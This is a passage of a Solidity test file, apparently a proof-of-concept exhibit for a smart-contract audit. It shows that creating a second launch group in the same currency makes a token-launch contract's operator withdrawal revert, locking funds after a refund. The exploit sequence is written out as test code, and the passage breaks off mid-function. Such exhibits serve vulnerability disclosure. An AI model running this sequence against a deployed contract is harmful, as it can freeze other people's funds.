// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L11b1b2b3_r4 is ExhibitHarness {
    bytes32 internal constant WINNER_ID = bytes32(uint256(0x1001));
    bytes32 internal constant REFUND_ID = bytes32(uint256(0x1002));
    bytes32 internal constant GROUP_B = bytes32(uint256(0x2001));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _createTwoParticipations();
        _finalizeAndComplete();

        // Victim claims a refund (claim's narrative step)
        _attacker(user2);
        _claimRefund();

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(withdrawable, 0, "nothing withdrawable");

        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawable);

        // Probe 1: operator withdrawal must succeed before the blocking state
        vm.prank(testWithdrawalAddress);
        bool okBefore = _probe("operator_withdraw", address(launch), data);

        // Attack: a new launch group is created for the next launch phase (same currency)
        _attacker(manager);
        _createSecondGroup();

        // Probe 2: a fresh withdrawal of the same kind now reverts
        vm.prank(testWithdrawalAddress);
        bool okAfter = _probe("operator_withdraw", address(launch), data);

        assertTrue(okBefore, "withdraw failed before attack");
        assertFalse(okAfter, "withdraw succeeded after attack");
    }

    function _createTwoParticipations() private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = WINNER_ID;
        ids[1] = REFUND_ID;

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        _setupParticipations(ids, users);
    }

    function _finalizeAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = WINNER_ID;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimRefund() private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: REFUND_ID,
            userId: bytes32(uint256(2)),
            userAddress: user2,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user2);
        launch.claimRefund(req, sig);
    }

    function _createSecondGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser